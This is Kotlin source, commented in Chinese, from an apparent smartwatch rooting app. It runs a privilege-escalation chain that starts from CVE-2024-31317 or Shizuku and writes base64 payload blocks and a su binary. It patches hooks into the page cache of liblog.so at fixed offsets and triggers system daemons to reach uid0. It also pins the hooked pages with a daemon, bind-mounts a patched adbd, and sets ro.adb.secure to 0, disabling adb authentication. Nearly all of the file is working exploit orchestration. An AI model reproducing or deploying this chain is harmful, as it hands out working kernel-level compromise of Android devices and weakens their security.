package com.oww.jailbreak.root

import android.content.Context
import android.util.Base64
import android.util.Log
import android.os.Build
import java.io.File
import java.io.FileOutputStream
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.CancellationException
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch

/**
 * 把 ../临时ROOT/run.sh 的整条链搬到手表上，用 Shizuku 提供的 shell 权限执行：
 *
 *   校验固件 → 准备资产 → 分两段把载荷写进 liblog.so 的页缓存（借 DF app 的 IPsec）
 *   → 触发 vold/init/installd/HAL → 验证 uid0 通道
 *
 * 和 PC 脚本的唯一区别：m.img 直接复用表上已有的 /sdcard/m.img（PC 跑过一次就会留下）。
 */
object Escalation {

    data class Progress(val step: Int, val total: Int, val text: String)
    data class Result(val ok: Boolean, val message: String)

    private const val TOTAL = 9
    private const val TMP = "/data/local/tmp"
    private const val BLK = "$TMP/_zy_blk"
    private const val DF_PKG = "com.furruka.ghost"
    private const val DF_ACTIVITY = "com.ghost.exploit.MainActivity"
    private const val DF_RECEIVER = "com.ghost.exploit.P1Receiver"
    private const val LOG = "/sdcard/Android/data/com.furruka.ghost/files/t056.log"
    private const val IMG = "/sdcard/m.img"

    private val daemonDeployment = DaemonDeployment()

    /**
     * @param postScript 追加在提权脚本**同一个 shell** 里执行的命令（例如 insmod）。
     *   脚本一结束、钩子还在页缓存里时立刻执行，避免再新起 Shizuku 进程挤占内存。
     */
    suspend fun run(
        ctx: Context,
        progress: (Progress) -> Unit,
        postScript: String? = null,
    ): Result {
        suspend fun step(n: Int, text: String) {
            android.util.Log.d("Escalation", "step $n/$TOTAL $text")
            com.oww.jailbreak.JbLog.line("")
            com.oww.jailbreak.JbLog.line("=== [$n/$TOTAL] $text ===")
            progress(Progress(n, TOTAL, text))
        }

        // Recovery must also work on unsupported devices; target checks apply before new writes.
        CveBootstrap.recoverUnsafeSetting(ctx)?.let { return Result(false, it) }
        RootDeviceCheck.rejection()?.let { return Result(false, it) }

        if (RebootGuard.isRebootRequired(ctx)) {
            return Result(false, "上次已提示需要重启；请先重启手表，再点击提权。")
        }

        // 引导顺序：Shizuku 已授权优先（更快、无额外进程）；否则用 CVE-2024-31317 自举。
        val cveAllowed = RootDeviceCheck.usesCveBootstrap() &&
            CveBootstrap.canWriteSecureSettings(ctx) &&
            !Shell.hasPermission()
        if (cveAllowed) {
            step(1, "CVE Shell")
            CveBootstrap.exportStartScript(ctx)
            val err = CveBootstrap.activate(ctx)
            if (err == null) {
                Shell.preferCveShell()
            } else if (CveBootstrap.recoveryError.value != null) {
                return Result(false, err)
            } else if (!Shell.hasAnyShell()) {
                RebootGuard.markRebootRequired(ctx)
                return Result(
                    false,
                    err + "\n\n激活脚本：adb shell sh '${CveBootstrap.startScriptPath(ctx)}'",
                )
            }
        } else if (!Shell.hasAnyShell()) {
            CveBootstrap.exportStartScript(ctx)
            return Result(
                false,
                if (!RootDeviceCheck.usesCveBootstrap()) {
                    "请先启动 Shizuku 并授权本应用。"
                } else {
                    "没有可用的 Shell：Shizuku 未运行，且本应用缺少 WRITE_SECURE_SETTINGS。\n" +
                        "执行一次即可（之后完全不需要 Shizuku）：\nadb shell pm grant " +
                        ctx.packageName + " android.permission.WRITE_SECURE_SETTINGS"
                },
            )
        }

        // 1. 固件 / 电量 / 内存：合并成一次 shell，减少 CVE rootshell 往返。
        step(1, "校验固件/电量/内存")
        val pre = Shell.exec(
            "echo __FW__\$(getprop ro.build.display.id); " +
                "echo __K__\$(uname -r); " +
                "echo __ENF__\$(getenforce); " +
                "echo __MOD__\$(grep -c dfselperm /proc/modules 2>/dev/null); " +
                "echo __BATT__\$(cat /sys/class/power_supply/battery/capacity 2>/dev/null); " +
                "am kill-all 2>/dev/null; sleep 2; " +
                "echo __MEM__\$(cat /proc/meminfo 2>/dev/null | awk '/MemAvailable/{print \$2}')",
            30_000,
        )
        fun preValue(name: String): String =
            pre.out.lineSequence().firstOrNull { it.startsWith(name) }
                ?.substringAfter(name)?.trim().orEmpty()
        val fw = preValue("__FW__")
        val kernel = preValue("__K__")
        val enf = preValue("__ENF__")
        val moduleCount = preValue("__MOD__")
        val battery = preValue("__BATT__")
        val memAvail = preValue("__MEM__").toIntOrNull() ?: 0
        RootTargetPolicy.rejection(Build.MODEL.orEmpty(), fw, kernel, Build.VERSION.SDK_INT)
            ?.let { return Result(false, it) }
        if (enf == "Permissive" && moduleCount != "0") {
            RebootGuard.markRebootRequired(ctx)
            return Result(false, "已有生效的载荷（Permissive + dfselperm）。重复写入会破坏正在执行的钩子，请先重启手表")
        }
        val battPct = battery.toIntOrNull()
        if (battPct != null && battPct < 30) {
            return Result(false, "电量过低（$battPct%），提权过程可能中途断电，请先充电再试")
        }
        if (memAvail in 1 until 150_000) {
            return Result(false, "可用内存不足（${memAvail / 1024}MB / 建议≥150MB），请先清理后台应用或重启手表后再试")
        }

        // 官方同款：上一次 h1 钩子还在 liblog.so 页缓存里时，重喷会发生
        // init 踩空 → SIGABRT → 内核重启。必须先让用户重启清空页缓存。
        val hookNow = Shell.exec(
            "dd if=/system/lib/liblog.so bs=1 skip=16228 count=16 2>/dev/null | od -An -tx1 | tr -d ' \\n'",
            5_000,
        ).out.trim()
        if (hookNow == "05f04ebb06f0c2ed0446686826680428") {
            RebootGuard.markRebootRequired(ctx)
            return Result(false, "上一次的 h1 钩子还留在页缓存里，此时再提权必重启；请先重启手表")
        }

        // 2. m.img：缺失/大小不对时自己释放，不再要求电脑跑脚本
        step(2, "检查 m.img")
        val imgSize = Shell.exec("stat -c %s $IMG 2>/dev/null").out.trim().toLongOrNull() ?: 0L
        if (imgSize != 16_777_216L) {
            step(2, "释放内置 m.img（约 16MB，请稍候）")
            var released = false
            if (!Shell.hasAnyShell()) {
                return Result(false, "Shizuku 未授权，无法写入 /sdcard/m.img。请先授权 Shizuku 再重试。")
            }
            val w = Shell.writeStream(IMG, ctx.assets.open("m.img"), "644")
            released = w.ok
            if (!released && RootBridge.liveRootAvailable()) {
                released = runCatching {
                    val tmp = File(ctx.getExternalFilesDir(null), "m.img")
                    ctx.assets.open("m.img").use { input ->
                        FileOutputStream(tmp).use { output -> input.copyTo(output, 64 * 1024) }
                    }
                    val r = RootBridge.execRoot(
                        "cp '" + tmp.absolutePath + "' " + IMG + "; chmod 644 " + IMG + "; echo __MIMG_OK__",
                        30_000,
                    )
                    r.ok && r.out.contains("__MIMG_OK__") && File(IMG).length() == 16_777_216L
                }.getOrDefault(false)
            }
            if (!released) {
                // CVE rootshell 的 mount namespace 可能看不到 /sdcard；不要在这里回退到 Shizuku。
                // 后面会直接把内置 m.img 写到 /data/local/tmp/m.img，脚本只用它做完整性校验。
                step(2, "m.img 使用本地副本")
            } else {
                val after = Shell.exec("stat -c %s $IMG 2>/dev/null").out.trim().toLongOrNull() ?: 0L
                if (after != 16_777_216L) {
                    step(2, "m.img 使用本地副本")
                }
            }
        }

        // 2.5 本地 m.img：这个步骤原来夹在“准备 DF app”标签后面，
        // 实际 DD 传输时 UI 还停在 DF app，看起来像 DF app 卡死。
        step(2, "准备本地 m.img")
        // 先看本地已有副本；不能先 ln -sf 到 /sdcard——CVE shell 往往看不到 /sdcard，
        // 会把本来可用的 16MB 文件替换成坏软链，然后每次都重新 DD。
        var localImgSize = Shell.exec("stat -c %s $TMP/m.img 2>/dev/null").out.trim().toLongOrNull() ?: 0L
        if (localImgSize != 16_777_216L) {
            // 没有本地副本时才尝试软链；软链仍不可读就走 DD。
            Shell.exec("ln -sf $IMG $TMP/m.img 2>/dev/null")
            localImgSize = Shell.exec("stat -c %s $TMP/m.img 2>/dev/null").out.trim().toLongOrNull() ?: 0L
        }
        if (localImgSize != 16_777_216L) {
            Shell.exec("rm -f $TMP/m.img")
            val w = Shell.writeStream("$TMP/m.img", ctx.assets.open("m.img"), "644", deadlineMillis = 300_000L, size = 16_777_216L)
            if (!w.ok) return Result(false, "写入 /data/local/tmp/m.img 失败：" + (w.err ?: "未知错误"))
            localImgSize = Shell.exec("stat -c %s $TMP/m.img 2>/dev/null").out.trim().toLongOrNull() ?: 0L
            if (localImgSize != 16_777_216L) return Result(false, "本地 m.img 大小不对（$localImgSize）")
        }

        // 3. DF app：优先用 App 自己的 PackageManager 判断，避免每次都通过 CVE shell
        // 跑 pm path；只有首次未安装时才走 pm install。
        step(3, "准备 DF app")
        val pm = ctx.packageManager
        val dfInfo = runCatching { pm.getApplicationInfo(DF_PKG, 0) }.getOrNull()
        if (dfInfo == null) {
            step(3, "安装 DF app（首次）")
            val w = Shell.writeStream("$TMP/_dfroot_app.apk", ctx.assets.open("dfroot.apk"), "644")
            if (!w.ok) return Result(false, "推送 DF app 失败：${w.err}")
            val ins = Shell.exec("pm install -r -d $TMP/_dfroot_app.apk", 90_000)
            if (!ins.out.contains("Success")) return Result(false, "DF app 安装失败：${ins.out.take(120)}${ins.err ?: ""}")
        } else if (!dfInfo.enabled) {
            // 仅被 r.sh disable-user 时需要解禁，一次命令即可。
            step(3, "解禁 DF app")
            Shell.exec("pm enable $DF_PKG", 10_000)
        }

        // 4. 资产
        step(4, "写入通道脚本与载荷块")
        val prep = buildString {
            append("mkdir -p $BLK; rm -rf ${RootBridge.DIR}; ")
            // 与 run.sh 第 3 步对齐：准备期间先放保险文件并停掉 DF app，
            // 防止它在资产还没就位时误跑、把半成品写进页缓存（这就是会重启的根因之一）
            append("touch $TMP/_t271_nop2; am force-stop $DF_PKG; ")
            append("dd if=/dev/zero of=$TMP/_ts_pid bs=1 count=4 2>/dev/null; chmod 666 $TMP/_ts_pid; ")
            append(b64Write("$TMP/r.sh", ctx.assets.open("r.sh").readBytes(), "666"))
            // /data/local/tmp 由 shell 拥有，但不能覆盖上一次 root 写入的 root:root su；
            // 先删除旧文件，确保本次写入的是资产里的 su v9。
            append("rm -f $TMP/su $TMP/_sumy_escalate.sh; ")
            append(b64Write("$TMP/su", ctx.assets.open("su").readBytes(), "755"))
            append(b64Write("$TMP/_sumy_escalate.sh", ctx.assets.open("_sumy_escalate.sh").readBytes(), "755"))
            append(b64Write("$TMP/_chunk_idx", ctx.assets.open("ci80").readBytes(), "666"))
            val blocks = ctx.assets.list("blocks").orEmpty().sorted()
            for (name in blocks) {
                append(b64Write("$BLK/$name", ctx.assets.open("blocks/$name").readBytes(), "666"))
            }
        }
        val prepRes = Shell.exec(prep, 120_000)
        android.util.Log.d(
            "Escalation",
            "prep done rc=${prepRes.code} err=${prepRes.err} out=${prepRes.out.takeLast(600)}",
        )
        if (!prepRes.ok) return Result(false, "写资产失败：${prepRes.err}")

        // 5. 官方单进程脚本：喷写 -> 中和 -> 触发 全在 uid2000 shell 内完成，
        // 不再由 App 侧分步注入，避免 h1 钩子落地后 App 还没发触发的时间差。
        step(5, "单进程喷写 / 触发")
        // 流式执行：脚本每一行 say 都实时刷到界面，崩了也能看到崩在哪一步。
        val scriptCmd = buildString {
            append("cd $TMP && chmod 755 _sumy_escalate.sh 2>/dev/null; chmod 755 su 2>/dev/null; ")
            append("sh _sumy_escalate.sh")
            if (!postScript.isNullOrBlank()) {
                append("; echo __SCRIPT_RC__\$?; ")
                append(postScript)
            }
        }
        val script = Shell.execStreaming(
            scriptCmd,
            240_000,
        ) { line -> com.oww.jailbreak.JbLog.line("   " + line) }
        if (!script.ok) {
            android.util.Log.e("Escalation", "script failed err=${script.err} out=${script.out.takeLast(800)}")
            return Result(false, "单进程脚本执行失败：" + (script.err ?: script.out.take(160)))
        }
        android.util.Log.d("Escalation", "script rc=${script.code} out=\n${script.out}")

        // 6. 验证：官方脚本已经写好 ready/rc；不要再做 20 次 TCP id -u，
        // CVE rootshell 在 5565 会返回 uid=2000，导致明明 root 已成功却空等。
        step(6, "验证 uid0 通道")
        val verify = Shell.exec(
            "cat $TMP/_sumy_esc.rc 2>/dev/null; echo __V__; " +
                "cat ${RootBridge.DIR}/ready 2>/dev/null; echo __V__; " +
                "p=\$(cat ${RootBridge.DIR}/pid 2>/dev/null); " +
                "if [ -n \"\$p\" ] && [ -d /proc/\$p ]; then echo PID_LIVE; else echo PID_DEAD; fi",
            8_000,
        )
        val verifyText = verify.out
        android.util.Log.d("Escalation", "verify:\n$verifyText")
        val readyOk = verifyText.contains("uid=0") && verifyText.contains("ok")
        val pidLive = verifyText.contains("PID_LIVE")
        if (!readyOk || !pidLive) {
            RebootGuard.markRebootRequired(ctx)
            Shell.exec("am force-stop $DF_PKG; rm -rf ${RootBridge.DIR}", 8000)
            return Result(
                false,
                if (!readyOk) "脚本没有产出有效的 uid0 ready 状态。"
                else "root 通道曾启动但 r.sh 已退出（PID_DEAD）；请重试或重启手表。",
            )
        }
        val liveUid0 = true
        return if (liveUid0) {
            // 这次若是 Shizuku 提权，顺手把下一次需要的 WRITE_SECURE_SETTINGS 补上。
            if (RootDeviceCheck.usesCveBootstrap() && !CveBootstrap.canWriteSecureSettings(ctx)) {
                Shell.exec("pm grant ${ctx.packageName} android.permission.WRITE_SECURE_SETTINGS")
            }
            // 电脑端脚本没有 sumyd 这一步，这里也对齐：
            // 原来的守护进程要经 Shizuku relay 起进程 + sleep 2 + 探测，固定花 3 秒还占内存，
            // 而拿到 ready 之后 App 会立刻 insmod，暴露窗口只有 1~2 秒，没必要再养一个进程。
            RootBridge.closeQuietly()
            Result(
                ok = true,
                message = "已拿到 uid0 通道。",
            )
        } else {
            // 没起来就清场，避免残留半成品影响下一次
            Shell.exec("am force-stop $DF_PKG; rm -rf ${RootBridge.DIR}", 8000)
            Result(false, "载荷已写入但没等到 uid0。如果刚才卡顿或重启了，说明触发过重，下次会尝试更轻的方式。")
        }
    }

    private suspend fun stage(ctx: Context, from: Int, to: Int, withH1: Boolean, withH3: Boolean): Boolean {
        val list = buildString {
            if (withH3) append("0x9600 /system/lib/liblog.so h3\n")
            append("0x97fc /system/lib/liblog.so s00\n")
            append("0x980c /system/lib/liblog.so s01\n")
            append("0x981c /system/lib/liblog.so s02\n")
            append("0x982c /system/lib/liblog.so s03\n")
            append("0x983c /system/lib/liblog.so s04\n")
            append("0x984c /system/lib/liblog.so s05\n")
            for (k in from..to) append(String.format("0x%x /system/lib/liblog.so p%02d\n", 0x9604 + k * 16, k))
            if (withH1) append("0x3f64 /system/lib/liblog.so h1\n")
        }
        Shell.writeStream("$TMP/_zy_writes.txt", list.byteInputStream(), "666")

        // 用 DF app 的导出 P1Receiver 触发，而不是 MainActivity：
        // MainActivity 会把 DF app 拉到前台，管理器退到后台，内存紧张时容易被杀；
        // P1Receiver 在后台 bind P2Service，管理器可以一直保持前台。
        Shell.exec("touch $TMP/_t271_nop2; am force-stop $DF_PKG; sleep 1; " +
            "dd if=/dev/zero of=$TMP/_ts_pid bs=1 count=4 2>/dev/null; chmod 666 $TMP/_ts_pid; " +
            "rm -f $TMP/_t271_nop2; rm -f $LOG; " +
            // DF app 刚被 force-stop，普通 broadcast 不会投递给 stopped package，
            // 必须带 FLAG_INCLUDE_STOPPED_PACKAGES(0x20)。
            "am broadcast -a com.ghost.P1 -n $DF_PKG/$DF_RECEIVER -f 0x00000020")

        var fallbackStarted = false
        repeat(45) { round ->
            val last = Shell.exec("tail -1 $LOG 2>/dev/null").out
            if (last.contains("notrig") || last.contains("t292 done")) return true
            if (last.contains("exc:") || last.contains("Exception") || last.contains("FATAL") ||
                last.contains("t083 fail")
            ) {
                return false
            }
            // 某些 ROM 会拦 background receiver：8 秒还没有任何日志就回退到 MainActivity。
            if (!fallbackStarted && round >= 2 && last.isBlank()) {
                fallbackStarted = true
                Shell.exec("am start -n $DF_PKG/$DF_ACTIVITY")
            }
            delay(4000)
        }
        return false
    }

    /**
     * 部署守护进程（进程名 SuMyOWW212）：以 root 启动 assets/sumyd。
     * 它只读映射 liblog.so 中 hook 覆盖的区间并 mlock()，把这些页钉在 unevictable
     * 列表上，阻止 kswapd 回收 —— hook 寄生在页缓存里，被回收就会失效并导致 panic。
     * 不写任何文件、不碰 system 分区，进程被杀或重启后自动失效。
     */
    internal suspend fun deployDaemon(ctx: Context): Boolean {
        if (CveBootstrap.recoverUnsafeSetting(ctx) != null || RootDeviceCheck.rejection() != null) return false
        suspend fun probe(): Boolean? {
            val result = RootBridge.execRoot(DaemonDeployment.PROBE_COMMAND, 8_000)
            if (!result.ok || result.code != 0 || result.resultUnknown) return null
            return DaemonDeployment.runningFromOutput(result.out)
        }
        return try {
            daemonDeployment.ensureRunning(
                probe = ::probe,
                stage = {
                    Shell.writeStream("/data/local/tmp/sumyd", ctx.assets.open("sumyd"), "755").ok
                },
                start = {
                    // Never kill an existing instance: doing so releases its locked hook pages.
                    val cmd = "chmod 755 /data/local/tmp/sumyd; " +
                        "(cd /data/local/tmp && setsid nohup ./sumyd </dev/null >/dev/null 2>&1 &); " +
                        "sleep 2; " + DaemonDeployment.PROBE_COMMAND
                    val result = RootBridge.execRoot(cmd, 20_000)
                    result.ok && result.code == 0 && !result.resultUnknown &&
                        DaemonDeployment.runningFromOutput(result.out) == true
                },
            )
        } catch (cancelled: CancellationException) {
            throw cancelled
        } catch (_: Exception) {
            false
        }
    }


    /**
     * 让 adb shell 变 root：bind mount 补丁版 adbd 到 APEX 路径 + 改 ro.debuggable + 重启 adbd。
     * 全部是运行时操作（bind mount / 属性 / 进程重启），不写 system 分区，重启后恢复原状。
     */
    private suspend fun adbdRoot(ctx: Context) {
        runCatching {
            // 1. 写补丁工具（用 Shizuku 流式写，避免 base64 超长）
            Shell.writeStream("/data/local/tmp/adbd_root", ctx.assets.open("adbd_root"), "755")
            Shell.writeStream("/data/local/tmp/propset", ctx.assets.open("propset"), "755")
            // 2. bind mount + 改属性 + 重启 adbd
            val cmd = listOf(
                "umount -l /apex/com.android.adbd/bin/adbd 2>/dev/null",
                "mount --bind /data/local/tmp/adbd_root /apex/com.android.adbd/bin/adbd",
                "/data/local/tmp/propset /dev/__properties__ ro.debuggable 1 0",
                "setprop ro.adb.secure 0",
                "setprop service.adb.root 1",
                "ctl.restart adbd",
            ).joinToString("; ")
            RootBridge.execRoot(cmd, 20_000)
        }
    }

    private fun b64Write(path: String, bytes: ByteArray, mode: String): String {
        val b = Base64.encodeToString(bytes, Base64.NO_WRAP)
        return "echo '$b' | base64 -d > '$path' && chmod $mode '$path'; "
    }
}
